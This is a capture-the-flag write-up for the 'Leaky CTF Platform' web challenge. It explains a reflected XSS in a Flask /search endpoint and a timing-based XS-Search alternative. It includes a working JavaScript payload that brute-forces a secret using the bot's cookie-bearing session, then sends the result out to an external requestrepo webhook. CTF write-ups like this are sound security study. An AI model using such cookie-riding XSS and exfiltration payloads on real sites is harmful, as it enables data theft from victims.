# PolyU x NuttyShell Cybersecurity CTF 2026 Writeup

This writeup documents our solution to the Leaky CTF Platform challenge from the PolyU x NuttyShell Cybersecurity CTF 2026.

## Leaky CTF Platform

> **Category:** Web Exploitation

### What the Question Is
The "Leaky CTF Platform" challenge requires participants to retrieve a flag from an automated headless bot interacting with a Python-based Flask web application. The core objective is to uncover how the internal `CORRECT_FLAG` (a dummy flag) can be exposed by exploiting the application's search functionality, which acts as an oracle. Once the dummy flag is discovered, it can be exchanged for the real flag.

![Question Description](Leaky%20CTF%20Platform/question.png)

### How the Question Was Analysed
By thoroughly examining the provided source code, we uncovered two separate vulnerability paths: a highly likely **Unintended Solution** via a trivial Cross-Site Scripting (XSS) vulnerability, and the **Intended Solution** involving a sophisticated Time-Based Cross-Site Search (XS-Search) attack. 

#### 1. The Unintended Solution (Trivial XSS)
In `app/__init__.py`, the `/search` endpoint checks whether a user-provided flag is in the storage and returns the result using an unescaped Python f-string:
```python
return f'"{flag}" not found in our key-value store.', 200
```
Because Flask defaults to `text/html` response types, directly reflecting the `flag` query parameter creates a straightforward Reflected XSS vulnerability. As seen in `bot.py`, the bot sets the `admin_secret` cookie with `httpOnly: True` and `sameSite: 'Lax'` before visiting the attacker-supplied URL. Although `httpOnly` prevents JavaScript from accessing the cookie via `document.cookie`, injected scripts executing within the **same origin** (`localhost:5000`) can issue `fetch()` requests that automatically include the `httpOnly` cookie in the request headers. This effectively grants the attacker full access to the cookie-protected `/search` endpoint, enabling trivial brute-force extraction of the flag.

#### 2. The Intended Solution (Time-Based XS-Search)
A closer look at the environment configuration reveals the challenge author's true intent—a timing side-channel attack:
- **The Search Oracle:** The search validation uses a Python generator: `any(f for f in flags if f.startswith(flag))`. Because `any()` short-circuits, it halts immediately if a match is found. If the correct flag (always at `flags[0]`) matches the guess, the response is near-instantaneous ($O(1)$ time). If incorrect, it iterates over the rest of the array ($O(N)$ time).
- **The Timing Amplifier:** The `/spam_flags` endpoint arbitrarily allows inflating the `flags` array with up to 1,000,000 dummy entries. This artificially lengthens the $O(N)$ computation time, creating a measurable and distinct latency gap between a "correct guess" and an "incorrect guess."
- **The Environment Setup:** The `bot.py` expressly runs Chromium with `--disable-features=LocalNetworkAccessChecks` alongside a comment: `# purely prevent unintended solution`. Without this flag, a public attacker website cannot issue cross-network requests to `localhost`. This confirms the author intended for the exploit to be hosted on an external server, performing an XS-Search attack by coercing the bot to open multiple windows measuring the $O(1)$ vs $O(N)$ load times across the network. Furthermore, the bot's visit time is intentionally elevated to 60 seconds (`VISIT_SLEEP_SECOND = 60`) precisely to afford the attacker enough time to pad the `flags` list using `/spam_flags` (which is rate-limited) and execute the timing attack.

### What the Steps Took to Get the Solution
While the XS-Search timing attack is conceptually brilliant, capitalizing on the unintended XSS vulnerability presents a much more immediate and reliable extraction path. Here are the steps utilizing the unintended XSS technique to leak the dummy flag, exchange it, and exfiltrate the real flag:

1. **Construct the Exploit Payload:** We write a JavaScript payload designed to be executed by the bot. The script asynchronously brute-forces the 8-character hex string of the dummy flag `leakyctf{...}` by repeatedly calling the `/search` endpoint. Once the oracle responds with `'found in'`, it logs the character, iterates further, and ultimately submits the complete dummy flag to `/submit_flag` to receive the real flag.

    ```javascript
    (async () => {
      let k = 'leakyctf{';
      for (let i = 0; i < 8; i++) {
        // Concurrently test all possible hex characters for the next position
        const chars = await Promise.all(
          [...'0123456789abcdef'].map(async c => {
            const t = await fetch('/search?flag=' + k + c).then(r => r.text());
            // Oracle: Check if the response contains 'found in' and does not contain 'not'
            return t.includes('found in') && !t.includes('not') ? c : null;
          })
        );
        // Append the successfully matched character
        k += chars.find(c => c !== null);
      }
      k += '}';
      
      // Submit the recovered dummy flag to get the real flag
      const f = await fetch('/submit_flag?flag=' + k).then(r => r.text());
      
      // Exfiltrate the real flag to an external webhook
      await fetch('http://vwa7vgnw.requestrepo.com/?x=' + encodeURIComponent(f));
    })();
    ```

2. **Encode the Payload:** Formulate the exploit into an XSS payload using `<script>` tags and safely URL-encode it for the `flag` query parameter. 

3. **Trigger the Bot:** Submit the crafted `localhost` URL (`http://localhost:5000/search?flag=<script>...`) directly to the application's `/report` page. The headless bot is dispatched to visit the URL, effectively triggering the injected JavaScript inside its trusted session context.

4. **Retrieve the Flag:** Monitor the external RequestRepo logger (`http://vwa7vgnw.requestrepo.com/`). The bot runs the brute-force script entirely on the server side, extracts the real flag, and subsequently issues an HTTP callback appending the flag in the query parameters.

   ![Result](Leaky%20CTF%20Platform/result.png)

